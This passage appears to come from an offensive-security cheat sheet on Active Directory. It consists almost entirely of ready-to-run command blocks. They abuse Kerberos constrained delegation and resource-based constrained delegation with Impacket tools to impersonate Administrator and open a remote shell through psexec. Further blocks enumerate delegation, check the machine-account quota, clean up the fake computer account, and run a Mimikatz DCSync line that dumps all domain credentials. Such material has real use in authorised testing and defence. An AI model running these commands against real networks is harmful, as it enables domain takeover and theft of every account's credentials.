```

```bash
# Constrained: S4U from Linux
impacket-getST -spn 'cifs/<TARGET_FQDN>' -impersonate 'Administrator' \
  -hashes :<NT_HASH> '<DOMAIN>/<SERVICE_ACCOUNT>' -dc-ip <DC_IP>
export KRB5CCNAME=./Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

```bash
# RBCD: full chain from Linux
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -computer-pass '<PASSWORD>' \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -action write \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-getST -spn 'cifs/<TARGET_FQDN>' -impersonate 'Administrator' \
  -dc-ip <DC_IP> '<DOMAIN>/<FAKE_COMPUTER>$:<PASSWORD>'
export KRB5CCNAME=./Administrator.ccache
impacket-psexec -k -no-pass <TARGET_FQDN>
```

```bash
# Find delegation, check MAQ, and clean up RBCD
impacket-findDelegation '<DOMAIN>/<USERNAME>:<PASSWORD>' -dc-ip <DC_IP>
nxc ldap <DC_IP> -u '<USERNAME>' -p '<PASSWORD>' -M maq
impacket-rbcd -f '<FAKE_COMPUTER>$' -t <TARGET_COMPUTER> -action remove \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
impacket-addcomputer -computer-name '<FAKE_COMPUTER>$' -action delete \
  -dc-ip <DC_IP> '<DOMAIN>/<USERNAME>:<PASSWORD>'
```

```text
# Mimikatz DCSync
lsadump::dcsync /all
```
